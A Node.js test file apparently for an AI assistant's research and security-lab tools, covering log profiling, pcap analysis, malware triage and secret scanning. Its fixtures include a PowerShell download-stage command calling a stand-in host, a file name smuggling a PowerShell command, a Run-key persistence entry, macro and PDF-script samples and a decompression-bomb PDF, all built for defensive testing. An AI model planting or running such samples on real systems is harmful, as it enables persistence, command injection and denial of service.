'use strict'
const fs = require('node:fs'),
  path = require('node:path'),
  cp = require('node:child_process'),
  assert = require('node:assert/strict')
const { scratch } = require('../app/pro-bridge.cjs')
const work = require('../app/work-connectors.cjs')
const { handler } = require('../app/work-actions.cjs')
const { route } = require('../app/routing.cjs')
// The unified tools replace these older routes whenever both are present.
const unified = ['research_web', 'doc_analytics', 'git_ops']
const root = path.resolve(__dirname, '..')
const python = path.join(root, 'runtime/python/python.exe')
const marks = []
function check(v, name) {
  assert.ok(v, name)
  marks.push(name)
  console.log('PASS  ' + name)
}
async function test(folder) {
  const put = (name, data) => fs.writeFileSync(path.join(folder, name), data)
  const d = '2026-12-20'
  put(
    'events.jsonl',
    [
      { action: 'open', bytes: 6 },
      { action: 'close', bytes: 507, token: 'EXCLUDEME', agent: 'UNCHECKED' },
      { action: 'open', bytes: 4 },
    ]
      .map((v) => JSON.stringify(v))
      .join('\n') + '\n{oops}\n',
  )
  put('wide.jsonl', JSON.stringify(Object.fromEntries(Array.from({ length: 40 }, (_, i) => ['f' + i, i]))) + '\n')
  put('costs.csv', 'name,amount,day\nA,5,' + d + '\nB,,2026-12-21\nC,10,2026-12-22\n')
  put('costs.tsv', 'name\tamount\nA\t6\nB\t3\n')
  put('bad.csv', 'name,amount\nA,6,7\n')
  put('empty.csv', 'name,amount\n')
  put('app.exe', fs.readFileSync(python))
  put('bad.exe', 'bad')
  const header = Buffer.from('d4c3b2a1020004000000000000000000ffff000001000000', 'hex')
  const packet = (t, n) => {
    const b = Buffer.alloc(16 + n)
    b.writeUInt32LE(t)
    b.writeUInt32LE(n, 8)
    b.writeUInt32LE(n, 12)
    return b
  }
  put('sample.pcap', Buffer.concat([header, packet(16, 89), packet(17, 1024)]))
  put('bad.pcap', 'not a packet capture')
  put(
    'sbom.json',
    JSON.stringify({ bomFormat: 'CycloneDX', components: [{ name: 'a', version: '2' }, { name: 'b' }] }),
  )
  put('spdx.json', JSON.stringify({ spdxVersion: 'SPDX-2.3', packages: [{ name: 'd', versionInfo: '1' }] }))
  put('syft.json', JSON.stringify({ descriptor: { name: 'syft' }, artifacts: [{ name: 'free' }] }))
  put('unknown.json', '{}')
  put('notes.md', 'Intro\nError budget is 12 minutes\nAnother line\nAn error budget is a limit.\n')
  put('notes with spaces.txt', 'Intro\nError budget is 40.\n')
  put('example.py', 'n=2\nif n:\n    n+=1\nelse:\n    n-=1\n')
  const cov = cp.spawnSync(
    python,
    [
      '-I',
      '-B',
      '-c',
      'import sys,runpy;sys.path.insert(0,sys.argv[1]);import coverage;c=coverage.Coverage(config_file=False,data_file=None,include=["*example.py"]);c.start();runpy.run_path("example.py");c.stop();c.json_report(outfile="coverage.json")',
      path.join(root, 'runtime/research'),
    ],
    { cwd: folder, windowsHide: true, encoding: 'utf8', timeout: 18000 },
  )
  if (cov.status !== 0) throw Error(cov.stderr.slice(-350))
  check(fs.existsSync(path.join(folder, 'coverage.json')), 'Coverage.py exercised an isolated Python fixture')
  const base = { active: async () => 'QA', available: () => true, project: () => ({ folder }) }
  const run = async (q, opts = {}) => {
    const intent = work.intent(q)
    return handler({ ...base, confirm: async () => true, ...opts })({
      sid: 'QA',
      name: intent.select,
      args: { file: 'wrong.txt' },
      intent,
      current: () => true,
    })
  }
  const routeFor = (q, mode = 'work') => {
    const body = {
      messages: [
        { role: 'system', content: 'system' },
        { role: 'user', content: q },
      ],
      tools: [...work.names.filter((n) => !unified.includes(n)), 'read', 'write', 'pwsh'].map((name) => ({ function: { name } })),
    }
    const turn = require('../app/tool-safety.cjs').turn()
    route(body, mode, '', turn)
    return { turn, body }
  }
  const requests = [
    ['hey can u profile events.jsonl', 'log_profile', /3 valid records.*1 invalid.*3 matched/],
    ['profile events.jsonl top bytes', 'log_profile', /507 on line 2/],
    ['profile events.jsonl where action=open', 'log_profile', /2 matched/],
    ['profile wide.jsonl', 'log_profile', /Fields not shown here · f18, f19, .*f35, f36, .*f39/],
    ['profile costs.csv with DuckDB', 'data_profile', /3 rows.*3 columns/],
    ['check missing values in costs.tsv', 'data_profile', /2 rows.*2 columns/],
    ['inspect sample.pcap', 'capture_summary', /2 packets read.*1,113 captured bytes.*1\.000000/],
    ['check app.exe metadata', 'file_identity', /SHA-256 .*[\da-f]{64}[\s\S]*PE32/],
    ['review coverage.json', 'test_coverage', /3 of 4[\s\S]*example\.py.*1 missing.*5/],
    ['summarize sbom.json', 'inventory_summary', /2 entries.*1 missing/],
    ['show spdx.json inventory', 'inventory_summary', /SPDX.*1 entries.*0 missing/],
    ['show syft.json inventory', 'inventory_summary', /Syft.*1 entries.*1 missing/],
    ['can u find "error budget" in notes.md', 'reference_search', /2 matching lines[\s\S]*Line 2/],
    ['find "error budget" in "notes with spaces.txt"', 'reference_search', /1 matching lines[\s\S]*Line 2/],
  ]
  for (const [q, name, expect] of requests) {
    const { body, turn } = routeFor(q)
    check(
      turn.integrationIntent?.select === name &&
        body.tools?.length === 1 &&
        body.tools[0].function.name === name &&
        body.tool_choice === 'required',
      'Scoped Work route for ' + q,
    )
    let asks = 0
    const r = await run(q, {
      confirm: async () => {
        asks++
        return true
      },
    })
    if (!expect.test(r.evidence)) throw Error('Review ' + q + ' ' + r.evidence?.slice(0, 245))
    check(
      asks === 1 && r.source?.sha256?.length === 64,
      'Verified evidence and file selection for ' + q,
    )
  }
  check(!routeFor('profile events.jsonl', 'chat').body.tools, 'No tool access in Chat')
  const helper = require('../app/research.cjs')
  for (const q of [
    'do not inspect sample.pcap',
    'can u just explain how to profile events.jsonl',
    'profile ../events.jsonl',
    'profile txt.jsonl and write a report',
    'profile a.csv b.csv',
    'inspect https://example.com/sample.pcap',
    'run app.exe and check metadata',
    'profile private.jsonl',
    'profile events.jsonl where key=x;run',
    'search "hello" in ../notes.md',
    'check c:\\windows\\file.exe metadata',
    'review coverage.json then send it',
  ]) {
    check(!helper.parse(q), 'No automatic file action for ' + q)
  }
  for (const q of [
    'profile bad.csv',
    'profile empty.csv',
    'check bad.exe metadata',
    'inspect bad.pcap',
    'show inventory unknown.json',
  ]) {
    await assert.rejects(() => run(q), /could not be verified|could not complete/)
    check(true, 'Unreadable or inconsistent input rejected for ' + q)
  }
  let ok = false
  await assert.rejects(() => run('profile events.jsonl', { confirm: async () => false }), /Cancelled/)
  check(true, 'Decline prevents processing')
  await assert.rejects(
    () =>
      run('profile events.jsonl', {
        confirm: async () => {
          ok = true
          return true
        },
        project: () => ({ folder: ok ? path.dirname(folder) : folder }),
      }),
    /Project changed/,
  )
  check(true, 'A project change during confirmation cancels the tool')
  const src = path.join(folder, 'notes.md'),
    ev = require('../app/evidence.cjs')
  await scratch(async (tmp) => {
    const saved = await ev.boundedCopy(tmp, src, 'notes.md', 1024)
    put('notes.md', 'modified')
    check(!(await ev.sameFile(src, saved.record)), 'Change while reading invalidates verification')
  })
  const home = path.join(folder, 'home')
  fs.mkdirSync(path.join(home, 'storages'), { recursive: true })
  let projectId = 'A'
  const journal = { home, project: () => ({ id: projectId, folder }) }
  const save = 'save finding retry as open "Confirm the retry interval"'
  check(
    routeFor(save).turn.integrationIntent?.select === 'case_record',
    'A named finding has a dedicated route',
  )
  await assert.rejects(() => run(save, { ...journal, confirm: async () => false }), /Cancelled/)
  check(
    !fs.existsSync(path.join(home, 'storages', 'casebooks.json')),
    'Rejecting a finding leaves no journal',
  )
  const saved = await run(save, journal)
  check(saved.evidence.includes('Confirm the retry interval'), 'Confirmed entry saved and reread')
  const linked = await run('save finding summary as confirmed "Check the draft" linked to retry', journal)
  check(linked.evidence.includes('→ retry'), 'Link one finding to another')
  await assert.rejects(() => run('forget finding retry', journal), /links to this/)
  check(true, 'A referenced record cannot be removed accidentally')
  const list = await run('show findings', journal)
  check(
    list.evidence.includes('Check the draft') && list.evidence.includes('retry interval'),
    'Fresh request reads both findings',
  )
  const filter = await run('show open findings', journal)
  check(
    !filter.evidence.includes('draft') && filter.evidence.includes('retry interval'),
    'Status filter excludes confirmed records',
  )
  projectId = 'B'
  check(
    (await run('show findings', journal)).evidence.includes('No entries'),
    'Findings stay separate across projects',
  )
  projectId = 'A'
  check(
    (await run('update finding retry as confirmed "Checked the interval"', journal)).evidence.includes(
      'Checked the interval',
    ),
    'Replace a finding after review',
  )
  await assert.rejects(
    () =>
      run('remove finding summary', {
        ...journal,
        confirm: async () => {
          projectId = 'B'
          return true
        },
      }),
    /project or journal changed/,
  )
  projectId = 'A'
  check(
    (await run('show finding summary', journal)).evidence.includes('draft'),
    'Project change between review and save cancels the change',
  )
  await run('remove finding summary', journal)
  await run('remove finding retry', journal)
  check(
    (await run('show findings', journal)).evidence.includes('No entries'),
    'Explicit removal verified on disk',
  )
  check(
    !require('../app/casebook.cjs').parse('save finding x as open "api key example"'),
    'Refuse sensitive labels in finding text',
  )
  const pkg = JSON.parse(fs.readFileSync(path.join(root, 'docs/Research packages.json'), 'utf8'))
  for (const [file, sha] of Object.entries(pkg.files)) {
    const p = path.resolve(root, 'runtime/research', file)
    assert(p.startsWith(path.resolve(root, 'runtime/research') + path.sep))
    assert.equal(
      require('node:crypto').createHash('sha256').update(fs.readFileSync(p)).digest('hex'),
      sha,
      file,
    )
  }
  check(true, 'Research package checksums match all ' + Object.keys(pkg.files).length + ' installed files')
}
// Suspicious files and saved traffic, all made here and harmless. A partial look must never read like a clean result.
const CAPTURES = String.raw`
import os, socket, struct, sys, zipfile, zlib
os.chdir(sys.argv[1])
E = b'\x02' * 6 + b'\x04' * 6 + b'\x08\x00'
def ip(dst, proto, load): return struct.pack('!BBHHHBBH4s4s', 0x45, 0, 20 + len(load), 1, 0, 64, proto, 0, socket.inet_aton('10.2.0.5'), socket.inet_aton(dst)) + load
def udp(load): return struct.pack('!HHHH', 5000, 53, 8 + len(load), 0) + load
def tcp(port, to, load, seq=1, flags=0x18): return struct.pack('!HHIIBBHHH', port, to, seq, 1, 0x50, flags, 1000, 0, 0) + load
def ask(name): return ip('192.0.2.53', 17, udp(struct.pack('!HHHHHH', 7, 0x100, 1, 0, 0, 0) + b''.join(bytes([len(x)]) + x.encode() for x in name.split('.')) + b'\0' + struct.pack('!HH', 1, 1)))
def hello(name, pad=0):
    n = name.encode(); own = struct.pack('!HBH', len(n) + 3, 0, len(n)) + n
    ext = (struct.pack('!HH', 51, pad) + b'k' * pad if pad else b'') + (struct.pack('!HH', 0, len(own)) + own if name else b'')
    body = b'\x03\x03' + b'r' * 32 + b'\0' + struct.pack('!H', 2) + b'\x13\x01\x01\0' + struct.pack('!H', len(ext)) + ext
    hs = b'\x01' + struct.pack('!I', len(body))[1:] + body
    return b'\x16\x03\x01' + struct.pack('!H', len(hs)) + hs
def save(name, packets, link=1, cut=0, head=E):
    data = struct.pack('<IHHiIII', 0xa1b2c3d4, 2, 4, 0, 0, 65535, link) + b''.join(struct.pack('<IIII', int(t), round(t % 1 * 1e6), len(head + b), len(head + b)) + head + b for t, b in packets)
    open(name, 'wb').write(data[:-cut] if cut else data)
web = lambda port, first: ip('203.0.113.9', 6, tcp(port, 80, first))
base = [(1000, ask('update.example.net')), (1001, ip('203.0.113.9', 6, tcp(5001, 443, hello('cdn.example.net')))), (1002, web(5002, b'GET /a HTTP/1.1\r\nHost: files.example.net\r\n\r\n')), (1003, web(5003, b'POST /up HTTP/1.1\r\nHost: files.example.net\r\nContent-Length: 500000\r\n\r\npart1'))]
save('ok.pcap', base); save('cut.pcap', base, cut=10); save('cuthead.pcap', base, cut=len(E + base[-1][1]) + 7)
save('raw.pcap', base, 101, head=b''); save('sll.pcap', base, 113, head=b'\0\0\0\1\0\6' + b'\4' * 8 + b'\x08\0'); save('sll2.pcap', base, 276, head=b'\x08\0\0\0\0\0\0\3\0\1\0\6' + b'\4' * 8); save('mac.pcap', base, 0, head=b'\x02\0\0\0'); save('radio.pcap', base, 105)
save('many.pcap', [(1000 + i, ask(f'n{i}.example.net')) for i in range(200) for _ in (0, 1)] + [(1900, ask('evil.example.org'))] + [(2000 + i, web(5002, f'GET /{i} HTTP/1.1\r\nHost: h{i}.example.net\r\n\r\n'.encode())) for i in range(60)] + [(2100, web(5002, b'PUT /drop HTTP/1.1\r\nHost: last.example.net\r\nContent-Length: 90000\r\n\r\nx'))])
big = hello('c2.example.net', 1700)
save('split.pcap', [(1000, ip('203.0.113.9', 6, tcp(5001, 443, big[:1400]))), (1000.1, ip('203.0.113.9', 6, tcp(5001, 443, big[1400:], 1401))), (1001, ip('203.0.113.9', 6, tcp(5002, 443, hello(''))))])
save('regular.pcap', [(1000 + i * 60 + i % 3 * .1 + k * .03, ip('203.0.113.9', 6, tcp(6000 + i, 443, b'' if k < 2 else b'x' * 100, flags=2 if not k else 0x18))) for i in range(12) for k in range(5)])
save('late.pcap', [(1000 + i * 60 + d, ip('203.0.113.9', 6, tcp(6000 + i, 443, b'x' * 50))) for i in range(12) for d in (0, .05, 1.6 + i % 4, 7 + i % 3)])
save('kept.pcap', [(1000 + i * 60 + d, ip('203.0.113.9', 6, tcp(6000, 443, b'x' * 50))) for i in range(12) for d in (0, .05)])
save('umlaut.pcap', [(1000, ask('www.xn--bcher-kva.example')), (1001, ask('evil.example.org'))])
save('steady.pcap', [(1000 + i * .01, ip('203.0.113.50', 6, tcp(7000, 443, b'y' * 50))) for i in range(1200)])
def block(kind, body): body += b'\0' * (-len(body) % 4); return struct.pack('<II', kind, len(body) + 12) + body + struct.pack('<I', len(body) + 12)
ng = block(0x0A0D0D0A, struct.pack('<IHHq', 0x1A2B3C4D, 1, 0, -1)) + block(1, struct.pack('<HHI', 1, 0, 0)) + b''.join(block(6, struct.pack('<IIIII', 0, 0, int(t * 1e6) & 0xffffffff, len(E + b), len(E + b)) + E + b) for t, b in base)
open('whole.pcapng', 'wb').write(ng)
open('cut.pcapng', 'wb').write(ng[:-30])
put = lambda name, data: open(name, 'wb').write(data)
reg = 'Windows Registry Editor Version 5.00\r\n\r\n[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\r\n"Helper"="C:\\\\helper.exe"\r\n'
put('wide.reg', b'\xff\xfe' + reg.encode('utf-16le')); put('padded.bin', b'\0' * (22 << 20) + reg.encode()); put('huge.bin', b'\0' * (21 << 20) + b'x' + b'\0' * (21 << 20))
def packed(name, parts):
    with zipfile.ZipFile(name, 'w', zipfile.ZIP_DEFLATED) as z:
        for n, d in parts.items(): z.writestr(n, d)
rel = lambda kind, to: f'<Relationships><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/{kind}" Target="{to}" TargetMode="External"/></Relationships>'
packed('invoice.docm', {'word/document.xml': '<w:p>Click Enable Content</w:p>', 'word/vbaProject.bin': b'placeholder', 'word/_rels/settings.xml.rels': rel('attachedTemplate', 'http://203.0.113.9/t.dotm')})
packed('letter.docx', {'word/document.xml': '<w:p>Hello</w:p>', 'word/_rels/document.xml.rels': rel('hyperlink', 'https://example.org')})
import bz2, gzip, io, tarfile
ole = b'\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1' + b'\0' * 600
put('two.gz', gzip.compress(b'clean') + gzip.compress(reg.encode())); put('cut.gz', gzip.compress(os.urandom(5000))[:-3000]); put('a.bz2', bz2.compress(reg.encode())); put('locked.xlsx', ole + 'EncryptedPackage'.encode('utf-16le') + b'\1' * 900); put('setup.msi', ole + b'MSCF\0\0\0\0' + b'\1' * 900); put('old.xls', ole + b'Rent')
packed('in.zip', {'a.txt': reg * 3}); put('in.zip.gz', gzip.compress(open('in.zip', 'rb').read())); put('log.gz', gzip.compress(b'all quiet'))
with tarfile.open('t.tar.gz', 'w:gz') as t: t.add('in.zip')
put('bomb.pdf', b'%PDF-1.5\n' + b''.join(b'%d 0 obj<</Type/ObjStm/N 1/First 4/Filter/FlateDecode>>stream\n' % i + zlib.compress(b'\0' * (20 << 20)) + b'\nendstream endobj\n' for i in range(6)))
packed('invoice.zip', {'invoice.pdf.exe': b'MZ harmless'}); packed('notes.zip', {'a.txt': reg}); packed('nested.zip', {'inner.7z': b'7z\xbc\xaf\x27\x1c' + b'\0' * 30})
put('other.7z', b'7z\xbc\xaf\x27\x1c' + bytes(range(256)))
pdf = lambda more: b'%PDF-1.5\n1 0 obj<</Type/Catalog' + more + b'>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF'
put('script.pdf', pdf(b'/OpenAction<</S/JavaScript/JS(app.alert)>>')); put('plain.pdf', pdf(b'/OpenAction[3 0 R/Fit]'))
put('hidden.pdf', b'%PDF-1.5\n5 0 obj<</Type/ObjStm/N 1/First 4/Filter/FlateDecode/Length 99>>stream\n' + zlib.compress(b'1 0 <</S/JavaScript/JS(app.alert)>>') + b'\nendstream endobj\n%%EOF')
os.makedirs('many'); [put(f'many/a{i:03}.txt', b'nothing') for i in range(120)]; put('many/z.reg', reg.encode())
put('far.bin', b'\0' * (5 << 20) + b'powershell -c start http://203.0.113.9/stage\0' + b''.join(b'http://h%d.example.net/x\0' % i for i in range(40)))
`
async function suspicious(folder) {
  const tools = require('../app/sec-tools.cjs'), { execFileSync } = cp
  fs.writeFileSync(path.join(folder, 'make.py'), CAPTURES)
  execFileSync(python, ['-I', path.join(folder, 'make.py'), folder], { stdio: 'inherit' })
  const lab = (action, file, more = {}) => tools.secLab({ action, file, ...more }, folder), net = (file, more) => lab('pcap_investigate', file, more), all = (r) => JSON.stringify(r)

  const name = 'invoice\u2019);New-Item ran-by-its-name.txt;(\u2019x.ps1', home = path.join(folder, 'Anna\u2019s files')
  fs.writeFileSync(path.join(folder, name), 'only text'); fs.mkdirSync(home); fs.copyFileSync(python, path.join(home, 'python.exe'))
  await lab('malware_triage', name)
  check(!fs.existsSync(path.join(folder, 'ran-by-its-name.txt')), 'The name of a file under test runs nothing')
  check((await lab('malware_triage', path.join(home, 'python.exe'))).findings[0].signatureStatus === 'Valid', 'A signed program is known as signed in a folder with a curly apostrophe')

  const ok = await net('ok.pcap')
  check(ok.httpRequests.some((r) => r.method === 'POST' && r.uri === '/up' && r.contentLength === '500000') && ok.httpRequests.some((r) => r.method === 'GET') && ok.httpRequestCount === 2, 'An upload that is longer than one packet is listed')
  for (const f of ['raw.pcap', 'sll.pcap', 'sll2.pcap', 'mac.pcap']) { const r = await net(f); check(r.matchedPackets === 4 && r.dnsQueries['update.example.net'] === 1 && r.tlsSnis['cdn.example.net'] === 1, 'Traffic is read in ' + f) }
  check(/105/.test((await net('radio.pcap')).error), 'An unknown kind of capture is named and not shown as empty')
  const many = await net('many.pcap'), evil = await net('many.pcap', { filter_name: 'EVIL.example' }), none = await net('many.pcap', { filter_name: 'nowhere.example' })
  check(many.dnsNameCount === 201 && 'evil.example.org' in many.dnsRarest && many.httpRequestCount === 61 && many.httpRequests.some((r) => r.uri === '/drop') && /20 of 201 DNS names/.test(many.notAllShown) && /of 61 web requests/.test(many.notAllShown) && !ok.notAllShown, 'Shortened lists say how much there is, and the rare name and the upload are in them')
  check(evil.dnsQueries['evil.example.org'] === 1 && Object.keys(evil.dnsQueries).length === 1 && !evil.httpRequests.length && evil.nameMatches === 1 && none.nameMatches === 0, 'One name can be looked for')
  const split = await net('split.pcap')
  check(split.tlsSnis['c2.example.net'] === 1 && split.tlsWithoutName === 1, 'A server name behind the first packet is found, and a connection without one is counted')
  const regular = await net('regular.pcap'), steady = await net('steady.pcap')
  check(regular.suspectedBeacons.length === 1 && Math.round(regular.suspectedBeacons[0].meanIntervalSec) === 60 && regular.suspectedBeacons[0].contacts === 12 && !steady.suspectedBeacons.length, 'Regular contacts are measured by contact and not by packet')
  for (const f of ['late.pcap', 'kept.pcap']) { const r = await net(f); check(r.suspectedBeacons.length === 1 && r.suspectedBeacons[0].contacts === 12, 'Regular contacts are found with a late goodbye and in one lasting connection: ' + f) }
  for (const said of ['b\u00fccher.example', 'https://evil.example.org/login', '*.example.org', 'hxxp://evil[.]example[.]org/x']) check((await net('umlaut.pcap', { filter_name: said })).nameMatches === 1, 'A name is found however it is written: ' + said)
  check((await net('many.pcap', { filter_name: '/drop' })).nameMatches === 1, 'Part of a web address can be looked for')
  for (const [f, whole] of [['cut.pcap', 4], ['cuthead.pcap', 3], ['cut.pcapng', 3]]) { const r = await net(f); check(r.totalPackets === whole && r.dnsQueries['update.example.net'] === 1 && /breaks off/.test(r.incomplete), 'What was read before the end of a broken file stays, and it says so: ' + f) }
  check(!ok.incomplete && !(await net('whole.pcapng')).incomplete && !(await net('regular.pcap')).incomplete && /not a capture/i.test((await net('bad.pcap')).error), 'A whole capture is not called incomplete')

  const triage = async (file) => (await lab('malware_triage', file)).findings[0] || {}
  const padded = await triage('padded.bin'), huge = await lab('malware_triage', 'huge.bin')
  check(padded.risk === 'MEDIUM' && padded.sha256?.length === 64, 'A file above 20 MB is checked and has its hash')
  check(huge.findings[0]?.sha256 === require('node:crypto').createHash('sha256').update(fs.readFileSync(path.join(folder, 'huge.bin'))).digest('hex') && huge.findings[0].risk === 'NOT CHECKED' && huge.notCheckedCount === 1 && /first and last 20 MB/.test(huge.findings[0].notLookedAt), 'A file that is only read in part is not called clean')
  // A clock that jumps stands for a slow drive or a very large file.
  const slow = (code) => JSON.parse(execFileSync(python, ['-c', `import sys,json,itertools,types
sys.path.insert(0, sys.argv[1]); import fc_sec
${code}`, path.join(root, 'runtime/python')], { cwd: folder, encoding: 'utf8' }))
  const late = slow(`c = itertools.count(0, 11); fc_sec._until = lambda r: 1000; fc_sec.time = types.SimpleNamespace(monotonic=lambda: next(c))
print(json.dumps(fc_sec.action_malware_triage({'file': 'huge.bin'})))`)
  check(late.findings[0]?.risk === 'NOT CHECKED' && !late.findings[0].sha256 && /hash/.test(late.findings[0].notLookedAt), 'A file too large for its hash still gives what was found: ' + all(late.findings))
  const over = slow(`fc_sec._until = lambda r: -1
print(json.dumps([fc_sec.action_pcap_investigate({'file': 'steady.pcap'}), fc_sec.action_malware_triage({'path': 'many'}), len(fc_sec._look_inside(None, open('bomb.pdf', 'rb').read())[0])]))`)
  check(over[0].totalPackets === 1000 && /The time was over after 8\d%/.test(over[0].incomplete), 'A capture that takes too long says how far it was read')
  check(over[1].filesScanned === 0 && over[1].filesSkippedCount === 121 && /0 of 121/.test(over[1].note), 'A folder that takes too long says that nothing is known')
  check(over[2] < 45 << 20, 'A small PDF cannot fill the memory')
  const crowd = await tools.secLab({ action: 'malware_triage', path: 'many' }, folder)
  check(crowd.findings[0].file.endsWith('z.reg') && crowd.filesFound === 121 && crowd.filesScanned === 80 && crowd.filesSkippedCount === 41 && crowd.findingsNotListed === 40 && /80 of 121/.test(crowd.note), 'A large folder says what was left out, and scripts come first')
  const rules = async (file) => { const r = await triage(file); return r.risk + ' ' + (r.iocHits || []).map((h) => h.rule).join(' ') }
  const got = {}
  for (const f of ['wide.reg', 'invoice.docm', 'letter.docx', 'invoice.zip', 'notes.zip', 'nested.zip', 'two.gz', 'cut.gz', 'a.bz2', 'locked.xlsx', 'setup.msi', 'old.xls', 'in.zip.gz', 'log.gz', 't.tar.gz', 'other.7z', 'script.pdf', 'plain.pdf', 'hidden.pdf']) got[f] = await rules(f)
  check(got['wide.reg'] === 'MEDIUM run-key-persistence' && got['notes.zip'] === 'MEDIUM run-key-persistence', 'The rules reach UTF-16 text and packed files: ' + all(got))
  check(/MEDIUM.*office-macro/.test(got['invoice.docm']) && /outside-template/.test(got['invoice.docm']) && /MEDIUM program-inside/.test(got['invoice.zip']) && /MEDIUM.*pdf-script/.test(got['script.pdf']) && /MEDIUM.*pdf-script/.test(got['hidden.pdf']), 'Macros, outside templates, programs in archives and scripts in a PDF are named: ' + all(got))
  check(/^LOW/.test(got['letter.docx']) && /^LOW/.test(got['plain.pdf']) && /^NOT CHECKED/.test(got['nested.zip']) && /^NOT CHECKED/.test(got['other.7z']) && ['two.gz', 'cut.gz', 'a.bz2', 'locked.xlsx', 'setup.msi', 't.tar.gz'].every((f) => /^NOT CHECKED/.test(got[f])) && ['old.xls', 'log.gz'].every((f) => /^LOW/.test(got[f])) && got['in.zip.gz'] === 'MEDIUM run-key-persistence', 'An ordinary document stays LOW, and what cannot be opened is NOT CHECKED: ' + all(got))
  const far = await lab('binary_triage', 'far.bin')
  check(far.indicators.ips.includes('203.0.113.9') && far.indicators.commands.length === 1 && far.indicatorCounts.urls === 41 && far.searchedBytes === far.sizeBytes, 'The whole program is searched, and shortened lists have their full number')

  const code = 'Invoke-WebRequest http://files.example.net', wide = Buffer.from(code, 'utf16le'), codec = (op, data, more) => tools.secLab({ action: 'crypto_codec', op, data, ...more }, folder)
  for (const r of [await codec('b64_decode', wide.toString('base64')), await codec('hex_decode', wide.toString('hex')), await codec('xor_hex', Buffer.from(wide.map((b) => b ^ 7)).toString('hex'), { key: '07' })]) check(r.text === code && r.encoding === 'utf-16', 'A PowerShell command is decoded as UTF-16')
  check((await codec('b64_decode', Buffer.from('Grüße, plain').toString('base64'))).text === 'Grüße, plain', 'Other text stays UTF-8')

  const dns = require('node:dns').promises, real = dns.lookup, asked = []
  dns.lookup = async (h) => { asked.push(h); throw Error('no') }
  const who = await tools.netRecon({ action: 'ip_intel', target: 'anna-4711.login.invalid' }, folder)
  dns.lookup = real
  check(/name server/.test(who.error) && !asked.length && (await tools.netRecon({ action: 'ip_intel', target: 'localhost' }, folder)).classification === 'loopback', 'A suspicious name is not looked up, because its owner would see it')
  const far2 = JSON.parse(execFileSync(python, ['-c', `import sys,json,socket,urllib.request
def no(*a, **k): raise OSError('no')
socket.gethostbyaddr = urllib.request.urlopen = no
sys.path.insert(0, sys.argv[1]); import fc_sec
print(json.dumps(fc_sec.action_ip_intel({'target': '203.0.114.9'})))`, path.join(root, 'runtime/python')], { encoding: 'utf8' }))
  check(far2.passiveOnly === false && /arin/i.test(all(far2.asked)), 'A look-up that asks others does not call itself passive')

  // Everything these programs want from the web goes to a proxy on this PC, which notes it and refuses.
  const http = require('node:http'), seen = [], before = { ...process.env }
  const proxy = http.createServer((q, r) => { seen.push(q.method + ' ' + q.url); r.end('ok') }).on('connect', (q, s) => { seen.push('CONNECT ' + q.url); s.on('error', () => {}); s.end('HTTP/1.1 502 no\r\n\r\n') })
  await new Promise((go) => proxy.listen(0, '127.0.0.1', go))
  const here = 'http://127.0.0.1:' + proxy.address().port, own = path.join(folder, 'own')
  fs.mkdirSync(path.join(own, 'nuclei-templates'), { recursive: true }); fs.mkdirSync(path.join(folder, 'keys')); fs.writeFileSync(path.join(folder, 'keys', 'found.txt'), 'corptoken = CORPTOK-A1b2C3d4E5f6G7h8J9k0\n')
  fs.writeFileSync(path.join(folder, 'keys.yaml'), `detectors:\n- name: corp\n  keywords: [corptoken]\n  regex:\n    token: 'CORPTOK-[A-Za-z0-9]{20}'\n  verify:\n  - endpoint: ${here}/check\n    unsafe: true\n    headers: ["X: y"]\n`)
  Object.assign(process.env, { HTTP_PROXY: here, HTTPS_PROXY: here, NO_PROXY: '127.0.0.1,localhost', USERPROFILE: own, APPDATA: own, LOCALAPPDATA: own })
  try {
    const cli = async (tool, args) => { seen.length = 0; const r = await tools.secCli({ tool, args }, folder); return { ...r, seen: [...seen] } }
    for (const more of [[], ['--only-verified'], ['--results=verified'], ['--results', 'verified', '--no-verification']]) {
      const r = await cli('trufflehog', ['filesystem', 'keys', '--no-update', '--json', '--config', 'keys.yaml', ...more])
      check(!r.seen.length && r.stdout.includes('CORPTOK') && /not tried/.test(r.note), 'Found keys are listed and not tried out: ' + more.join(' ') + ' ' + all(r.seen))
    }
    check((await cli('trufflehog', ['--version'])).exitCode === 0 && /filesystem/.test(all(await cli('trufflehog', ['--help']))), 'Its version and help still work')
    for (const [tool, args] of [['syft', ['dir:keys', '-o', 'json']], ['trivy', ['fs', '--scanners', 'secret', 'keys']], ['nuclei', ['-u', here]]]) { const r = await cli(tool, args); check(!r.seen.some((x) => /^CONNECT/.test(x)), `A local run of ${tool} reports to nobody: ` + all(r.seen)) }
  } finally {
    for (const k of ['HTTP_PROXY', 'HTTPS_PROXY', 'NO_PROXY', 'USERPROFILE', 'APPDATA', 'LOCALAPPDATA']) if (before[k] === undefined) delete process.env[k]; else process.env[k] = before[k]
    proxy.close(); proxy.closeAllConnections()
  }
}
scratch(async (folder) => { await test(folder); await suspicious(folder) })
  .then(() => console.log(marks.length + ' research lab checks passed.'))
  .catch((e) => {
    console.error(e)
    process.exitCode = 1
  })
